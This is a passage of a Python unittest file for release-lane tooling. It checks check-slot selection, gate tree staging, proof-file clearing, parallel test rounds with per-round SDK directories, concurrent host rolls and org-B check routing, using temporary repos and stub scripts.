                f.write(json.dumps({"check": "billing.edge", "wall_ms": prd.RELEVANT_MAX_CHECK_S * 1000}) + "\n")
                f.write(json.dumps({"check": "billing.quick", "wall_ms": 5_200}) + "\n")
                f.write("not json\n")
            self.assertEqual(prd.long_checks(ref), ["billing.long"])
        self.assertEqual(prd.long_checks("/nonexistent/ref.jsonl"), [])
        self.assertEqual(prd.long_checks(None), [])

    def test_the_category_fills_its_slots_with_its_other_checks_and_says_what_it_left_out(self):
        import subprocess, tempfile
        rows = ["billing.long correctness billing heavy", "billing.longer correctness billing heavy"] + \
               [f"billing.b{i} correctness billing light" for i in range(5)]
        with tempfile.TemporaryDirectory() as d:
            with open(os.path.join(d, "giga.py"), "w") as f:
                f.write("import sys\nprint(" + repr("\n".join(rows)) + ")\n")
            script = prd.steps_script(d, [], d, relevant=[("billing", ["billing"])],
                                      relevant_skip=["billing.long", "billing.longer"])
            rel = next(l for l in script.splitlines() if l.startswith("REL=$("))
            out = subprocess.run(["bash", "-c", f"cd {d} && {rel} && echo \"$REL\""], capture_output=True, text=True).stdout.strip()
        got = out.split(",")
        self.assertNotIn("billing.long", got)
        self.assertNotIn("billing.longer", got)
        self.assertEqual(len(got), 5)                                   # the category's other checks took the slots
        self.assertIn("left out of the repeats", script)
        self.assertIn("billing.long,billing.longer", script)
        # Without a reference (or nothing long) the script is as before.
        self.assertNotIn("left out of the repeats", prd.steps_script(d, [], d, relevant=[("billing", ["billing"])]))


class GateStagingRuns(unittest.TestCase):
    """preprod-gate.sh stages the release's giga tree with its own copy of stage_giga's code. 2026-11-13: only
    stage_giga had the web inputs, so 639a6e22e's release gate failed Features ("web.cm_qr_link: skip, no
    apps/web in this checkout") after the same check passed on the PR lane. These run the gate's real staging
    block, with a local `bench`, against a throwaway repo."""

    HERE = os.path.dirname(os.path.abspath(__file__))

    def _stage(self, repo, root):
        import subprocess
        src = open(os.path.join(self.HERE, "preprod-gate.sh")).read()
        start = src.index('  GIGA_PATHS="verify/giga verify/compat"')
        end_mark = 'cp -p /opt/giga/targets.json \\$G/targets.json"\n'
        end = src.index(end_mark, start) + len(end_mark)
        block = src[start:end].replace("/opt/giga/targets.json", os.path.join(repo, "targets.json"))
        script = (f'set -e; REPO={repo}; GIGA_TREE=HEAD; GIGA_ROOT={root}; GIGA_DIR={root}/verify/giga\n'
                  'bench() { bash -c "$1"; }\n' + block)
        r = subprocess.run(["bash", "-c", script], capture_output=True, text=True)
        self.assertEqual(r.returncode, 0, r.stderr)

    def _repo(self, tmp):
        import subprocess
        repo = os.path.join(tmp, "repo")
        for f in ("verify/giga/giga.py", "verify/compat/c.txt", "apps/web/package.json", "docs/a.md",
                  "ptxp/install.sh", "targets.json"):
            os.makedirs(os.path.dirname(os.path.join(repo, f)), exist_ok=True)
            open(os.path.join(repo, f), "w").write("{}\n")
        g = ["git", "-C", repo, "-c", "user.email=t@t", "-c", "user.name=t"]
        subprocess.run(["git", "init", "-q", repo], check=True)
        subprocess.run(g + ["add", "-A"], check=True)
        subprocess.run(g + ["commit", "-qm", "t"], check=True)
        return repo

    def test_web_inputs_land_in_the_gate_tree(self):
        import tempfile
        with tempfile.TemporaryDirectory() as tmp:
            repo, root = self._repo(tmp), os.path.join(tmp, "tree", "abc123")
            self._stage(repo, root)
            for p in ("verify/giga/giga.py", "verify/giga/compat/c.txt", "apps/web/package.json", "docs/a.md", "ptxp/install.sh"):
                self.assertTrue(os.path.exists(os.path.join(root, p)), p)

    def test_a_tree_staged_without_the_web_app_is_rebuilt(self):
        import tempfile
        with tempfile.TemporaryDirectory() as tmp:
            repo, root = self._repo(tmp), os.path.join(tmp, "tree", "abc123")
            os.makedirs(os.path.join(root, "verify", "giga"))
            open(os.path.join(root, "verify", "giga", "giga.py"), "w").write("old\n")   # what the old stager left
            self._stage(repo, root)
            self.assertTrue(os.path.exists(os.path.join(root, "apps/web/package.json")))
            self.assertEqual(open(os.path.join(root, "verify/giga/giga.py")).read(), "{}\n")


class RollProofStartsClean(unittest.TestCase):
    """giga --out appends. The release gate copies /var/lib/giga/lane-roll-<sha12>.jsonl as its giga.jsonl, so
    lane-roll.sh must clear that file before each proof run, or a re-gate of the same commit reads the previous
    run's results as its own (2026-11-13: 639a6e22e's re-gate carried the first gate's web.cm_qr_link skip)."""

    def test_the_proof_file_is_removed_before_giga_writes_it(self):
        src = open(os.path.join(os.path.dirname(os.path.abspath(__file__)), "..", "lane-roll.sh")).read()
        out = '--out "$GOUT/lane-roll-$SHA12.jsonl"'
        rm = 'rm -f "$GOUT/lane-roll-$SHA12.jsonl"'
        self.assertIn(out, src)
        self.assertIn(rm, src, "lane-roll.sh no longer clears the proof file before the run")
        self.assertLess(src.index(rm), src.index(out))
        # nothing between the clear and the run may write the file
        self.assertNotIn("lane-roll-$SHA12.jsonl", src[src.index(rm) + len(rm):src.index(out)])


class StageGigaWebInputs(unittest.TestCase):
    """A web check (web.cm_qr_link) builds the commit's own web app on the lane: the staged tree carries
    apps/web and what its build reads from the repo root, next to verify/giga."""

    def test_web_inputs_are_archived_and_moved_into_the_tree(self):
        from unittest.mock import patch, MagicMock
        archived, scripts = [], []

        def fake_run(cmd, **kw):
            m = MagicMock(); m.returncode = 0; m.stdout = "3f2b0c8be598\n"; return m

        def fake_sub(cmd, **kw):
            if cmd[:3] == ["git", "-C", prd.REPO] and "archive" in cmd:
                archived.append(cmd)
            else:
                scripts.append(cmd[-1])
            m = MagicMock(); m.returncode = 0; m.stdout = b""; m.stderr = b""; return m
        with patch.object(prd, "run", side_effect=fake_run), patch.object(prd.subprocess, "run", side_effect=fake_sub):
            prd.stage_giga(SHA, base="/tmp/x", owner="giga-pr")
        paths = archived[0][archived[0].index(SHA) + 1:]
        for w in ("verify/giga", "apps/web", "docs", "skills/platinum", "ptxp/docs", "ptxp/prompts", "reports/experience", "infra/templates"):
            self.assertIn(w, paths)
        self.assertIn("for d in apps docs skills ptxp reports hosts infra; do", scripts[0])


class RelevantRoundsAtOnce(unittest.TestCase):
    """The 'tested your change' rounds run at the same time (2026-11-13 #3329: three rounds one after the other
    took 9.5 of 32 lane minutes, each round as long as compat.daytona_ts_sdk). These run the generated block
    against a fake giga that logs when each check starts and ends."""

    FAKE = r'''
import json, os, sys, threading, time
SLOW = {"compat.slow": 0.6}
SERIAL = {"isolation.alone"}
ROWS = ["compat.slow correctness compat heavy", "compat.a correctness compat light", "compat.b correctness compat light",
        "isolation.alone correctness compat light"]

class C:
    def __init__(self, i): self.id, self.serial = i, i in SERIAL

def load_checks():
    if os.environ.get("FAKE_NO_SERIAL_INFO"):
        raise ImportError("an older giga")
    return {r.split()[0]: C(r.split()[0]) for r in ROWS}

def ev(what, check):
    with open(os.environ["FAKE_EVENTS"], "a") as f:
        f.write(f"{time.time():.4f} {what} {check}\n")

def run_one(c, out, label, lock):
    ev("start", c)
    if c == "compat.slow":   # like compat.daytona_ts_sdk: its script goes into GIGA_SDK_DIR, then runs
        sdk = os.environ.get("GIGA_SDK_DIR", "-")
        with open(os.path.join(sdk, "daytona_ts.mjs"), "w") as f:
            f.write(label)
        with open(os.environ["FAKE_EVENTS"] + ".sdk", "a") as f:
            f.write(sdk + "\n")
    time.sleep(SLOW.get(c, 0.25)); ev("end", c)
    with lock, open(out, "a") as f:
        f.write(json.dumps({"check": c, "status": "pass", "label": label}) + "\n")

if __name__ == "__main__":
    a = sys.argv[1:]
    if a[0] == "list":
        print("\n".join(ROWS)); sys.exit(0)
    opt = {a[i]: a[i + 1] for i in range(1, len(a) - 1) if a[i].startswith("--")}
    checks = opt["--check"].split(","); par = int(opt["--parallel"]); lock = threading.Lock()
    with open(opt["--out"], "a") as f:
        f.write(json.dumps({"header": True}) + "\n")
    par_checks = [c for c in checks if c not in SERIAL]
    for i in range(0, len(par_checks), par):
        ts = [threading.Thread(target=run_one, args=(c, opt["--out"], opt["--label"], lock)) for c in par_checks[i:i + par]]
        [t.start() for t in ts]; [t.join() for t in ts]
    for c in checks:
        if c in SERIAL:
            run_one(c, opt["--out"], opt["--label"], lock)
    print(f"\n{opt['--label']} run fake ({len(checks)} sandboxes): {len(checks)} pass, 0 fail, 0 error, 0 skip")
'''

    def _run(self, env_extra=None):
        import subprocess, tempfile, time, json
        d = tempfile.mkdtemp()
        with open(os.path.join(d, "giga.py"), "w") as f:
            f.write(self.FAKE)
        script = prd.steps_script(d, ["compat.named"], d, relevant=[("compat", ["compat"])])
        block = script[script.index("REL=$("):]
        sdk = os.path.join(d, "sdk")
        os.makedirs(os.path.join(sdk, "node_modules", "@daytona", "sdk"))
        with open(os.path.join(sdk, "daytona_ts.mjs"), "w") as f:
            f.write("shared")
        self.sdk = sdk
        env = dict(os.environ, FAKE_EVENTS=os.path.join(d, "events"), GIGA_SDK_DIR=sdk, **(env_extra or {}))
        t0 = time.time()
        r = subprocess.run(["bash", "-c", f"set -u; cd {d}\n{block}"], capture_output=True, text=True, env=env)
        wall = time.time() - t0
        self.assertEqual(r.returncode, 0, r.stderr)
        rows = [json.loads(l) for l in open(os.path.join(d, "relevant.jsonl")) if l.strip()]
        rows = [x for x in rows if x.get("check")]
        events = [l.split() for l in open(os.path.join(d, "events"))]
        log = open(os.path.join(d, "relevant.log")).read()
        self.sdks = open(os.path.join(d, "events.sdk")).read().split()
        self.outdir = d
        return rows, events, log, wall, r.stdout

    @staticmethod
    def _overlaps(events):
        """({check: most checks running at once while it ran, itself included}, [(check, start, end)])."""
        worst, intervals, open_ = {}, [], {}
        for t, what, c in sorted(events, key=lambda e: float(e[0])):
            if what == "start":
                open_.setdefault(c, []).append(float(t))
            else:
                intervals.append((c, open_[c].pop(0), float(t)))
        for c, s, e in intervals:
            worst[c] = max(worst.get(c, 0), sum(1 for _, s2, e2 in intervals if s2 < e and e2 > s))
        return worst, intervals

    def test_rounds_overlap_every_check_runs_three_times_and_the_serial_check_runs_alone(self):
        rows, events, log, wall, out = self._run()
        counts = {}
        for x in rows:
            counts[x["check"]] = counts.get(x["check"], 0) + 1
        self.assertEqual(counts, {"compat.slow": 3, "compat.a": 3, "compat.b": 3, "isolation.alone": 3})
        worst, intervals = self._overlaps(events)
        slow = sorted(s for c, s, _ in intervals if c == "compat.slow")
        self.assertLess(slow[-1] - slow[0], 0.5, "the three rounds' slow check did not start together")
        self.assertEqual(worst["isolation.alone"], 1, "a serial check ran beside another check")
        self.assertLess(wall, 3 * 0.6 + 3 * 0.25, f"no faster than one round after the other ({wall:.2f} s)")
        labels = [l.split()[0] for l in log.splitlines() if " run fake " in l]
        self.assertEqual(labels[:3], ["pr-relevant-1", "pr-relevant-2", "pr-relevant-3"])   # joined in round order
        self.assertIn("3 rounds at once, 2 wide each: compat.slow,compat.a,compat.b", out)

    def test_each_round_writes_its_scripts_into_its_own_sdk_dir(self):
        # compat.daytona_ts_sdk copies daytona_ts.mjs into GIGA_SDK_DIR and runs it: three rounds sharing one dir
        # would truncate the script another round's bun is reading
        self._run()
        self.assertEqual(len(self.sdks), 3)
        self.assertEqual(len(set(self.sdks)), 3, f"rounds shared an SDK dir: {self.sdks}")
        for sdk in self.sdks:
            self.assertTrue(sdk.startswith(self.outdir + "/sdk-"), sdk)
            self.assertTrue(os.path.islink(os.path.join(sdk, "node_modules")))           # packages are shared
            self.assertEqual(os.path.realpath(os.path.join(sdk, "node_modules")), os.path.realpath(self.sdk + "/node_modules"))
            self.assertFalse(os.path.islink(os.path.join(sdk, "daytona_ts.mjs")))        # scripts are its own
        self.assertEqual(open(os.path.join(self.sdk, "daytona_ts.mjs")).read(), "shared")  # the shared copy untouched

    def test_an_older_giga_that_cannot_name_its_serial_checks_keeps_the_rounds_one_after_the_other(self):
        rows, events, log, wall, out = self._run({"FAKE_NO_SERIAL_INFO": "1"})
        self.assertEqual(len(rows), 12)
        self.assertNotIn("rounds at once", out)
        _, intervals = self._overlaps(events)
        slow = sorted((s, e) for c, s, e in intervals if c == "compat.slow")
        self.assertTrue(all(slow[i + 1][0] >= slow[i][1] for i in range(2)), "rounds overlapped without serial info")


if __name__ == "__main__":
    unittest.main()


class LaneRollHostsAtOnce(unittest.TestCase):
    """lane-roll.sh rolls the lane hosts at once (2026-11-16): the driver block, run for real around a stub
    roll_host, overlaps them, prints each host's lines together in host order, and fails with the host's reason."""

    def driver(self):
        src = open(os.path.join(os.path.dirname(os.path.dirname(os.path.abspath(__file__))), "lane-roll.sh")).read()
        a = src.index("declare -A RPID=()")
        b = src.index('  die "host roll failed on $rfail${why:+: $why}"\nfi\n', a) + len('  die "host roll failed on $rfail${why:+: $why}"\nfi\n')
        return src[a:b]

    def run_with(self, stub):
        import subprocess, tempfile, time as _t
        with tempfile.TemporaryDirectory() as d:
            script = (f'set -u\nD={d}\nLANE_HOSTS=(10.0.0.1 10.0.0.2)\n'
                      'log() { printf "[%s] %s\\n" "$(date -u +%T)" "$*"; }\n'
                      'die() { log "FAIL: $*"; echo "FAIL $*" > "$D/status"; exit 1; }\n'
                      ': > "$D/status"\n' + stub + "\n" + self.driver() + '\necho "PASS roll"\n')
            t0 = _t.time()
            r = subprocess.run(["bash", "-c", script], capture_output=True, text=True, timeout=30)
            return r, _t.time() - t0, open(os.path.join(d, "status")).read()

    def test_both_hosts_roll_at_once_and_print_in_host_order(self):
        stub = 'roll_host() { log "host $1: before"; sleep 1; log "host $1: after"; }'
        r, took, _ = self.run_with(stub)
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertLess(took, 1.8)                      # overlapped: one after the other is >= 2 s
        lines = [l.split("] ", 1)[1] for l in r.stdout.splitlines() if "] host" in l]
        self.assertEqual(lines, ["host 10.0.0.1: before", "host 10.0.0.1: after",
                                 "host 10.0.0.2: before", "host 10.0.0.2: after"])
        self.assertIn("PASS roll", r.stdout)

    def test_a_failing_host_fails_the_roll_with_its_reason(self):
        stub = ('roll_host() { log "host $1: before"; [ "$1" = 10.0.0.2 ] && die "deploy-hosts.sh failed on $1"; '
                'log "host $1: after"; }')
        r, _, status = self.run_with(stub)
        self.assertNotEqual(r.returncode, 0)
        self.assertNotIn("PASS roll", r.stdout)
        self.assertIn("host roll failed on 10.0.0.2: deploy-hosts.sh failed on 10.0.0.2", status)


class FullSuiteOrgB(unittest.TestCase):
    """2026-11-17: #3315's heavy check volume.deep.node_share_publish_commits_each_replica_once fails, by design,
    when node sharing is off; it passed as #3315's named check (org B) and failed every other PR's heavy tier."""

    def test_the_full_suite_runs_org_feature_checks_as_org_b(self):
        script = prd.steps_script("/g", [], "/out", full="/full")
        lines = script.splitlines()
        exc = next(l for l in lines if l.startswith('EXC=""'))
        self.assertIn('--exclude ' + ",".join(prd.FEATURE_ORG_CHECKS), exc)
        main_heavy = next(l for l in lines if "--cost heavy" in l and "--target lane " in l)
        main_destr = next(l for l in lines if "--cost destructive" in l and "--target lane " in l)
        self.assertIn("$EXC", main_heavy); self.assertIn("$EXC", main_destr)
        # Room for every destructive check: one past the budget is skipped, and that fails the gate. Both scripts agree.
        self.assertIn("--max-sandboxes 150 ", main_destr)
        gate = open(os.path.join(os.path.dirname(os.path.abspath(__file__)), "preprod-gate.sh")).read()
        self.assertIn("--cost destructive --parallel 1 --max-sandboxes ${PT_GATE_DESTRUCTIVE_SANDBOXES:-150} ", gate)
        orgb = [l for l in lines if "--target lane-ns" in l]
        self.assertEqual(len(orgb), 2)
        self.assertTrue(all("--match " + ",".join(prd.FEATURE_ORG_CHECKS) in l and 'if [ -n "$EXC" ]' in l for l in orgb))
        self.assertTrue(any("--cost heavy" in l for l in orgb) and any("--cost destructive" in l for l in orgb))

    def test_exc_is_set_only_with_a_lane_ns_target_and_a_giga_that_matches(self):
        import subprocess, tempfile
        exc = next(l for l in prd.steps_script("/g", [], "/out", full="/full").splitlines() if l.startswith('EXC=""'))
        with tempfile.TemporaryDirectory() as d:
            run = lambda: subprocess.run(["bash", "-c", f"cd {d}\n{exc}\necho \"[$EXC]\""], capture_output=True, text=True).stdout.strip().splitlines()[-1]
            open(os.path.join(d, "giga.py"), "w").write("import sys\nprint('--match' if '--help' in sys.argv else '')\n")
            open(os.path.join(d, "targets.json"), "w").write('{"lane": {}}')
            self.assertEqual(run(), "[]")                                   # no org B: everything runs as before
            open(os.path.join(d, "targets.json"), "w").write('{"lane": {}, "lane-ns": {}}')
            self.assertEqual(run(), "[--exclude " + ",".join(prd.FEATURE_ORG_CHECKS) + "]")

    def test_the_gate_routes_the_same_checks(self):
        src = open(os.path.join(os.path.dirname(os.path.abspath(__file__)), "preprod-gate.sh")).read()
        orgb = next(l for l in src.splitlines() if l.strip().startswith("ORGB="))
        self.assertEqual(orgb.split("=", 1)[1].strip().strip('"'), ",".join(prd.FEATURE_ORG_CHECKS))
        self.assertIn("\\$EXC", next(l for l in src.splitlines() if "--cost heavy --parallel $GATE_HEAVY_PARALLEL" in l))
